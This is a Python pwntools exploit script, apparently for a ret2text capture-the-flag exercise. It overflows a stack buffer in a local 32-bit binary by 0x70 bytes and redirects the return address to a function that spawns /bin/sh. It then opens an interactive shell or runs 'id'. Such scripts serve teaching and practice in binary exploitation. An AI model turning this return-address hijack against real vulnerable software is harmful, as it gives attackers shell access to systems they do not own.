#!/usr/bin/env python3
"""ret2text：把 main() 的返回地址覆盖为二进制中已有的 system("/bin/sh") 代码入口。"""
import os
from pwn import *

context.update(arch='i386', os='linux', log_level='info')

BIN = './ret2text'
RUNNER = os.environ.get('RUN32')
OFFSET = 0x70            # ebp - s = 0x6c，加上保存的 ebp 4 字节

elf = ELF(BIN, checksec=False)
secure_addr = elf.symbols['secure']


def start():
    argv = ([RUNNER] if RUNNER else []) + [BIN]
    return process(argv)


def main():
    p = start()
    p.recvuntil(b'anything?\n')
    payload = flat(b'A' * OFFSET, p32(secure_addr))
    p.sendline(payload)
    if os.environ.get('VERIFY'):
        p.sendline(b'echo PWNED_ret2text; id; exit')
        print(p.recvall(timeout=3).decode(errors='replace'))
    else:
        p.interactive()


if __name__ == '__main__':
    main()
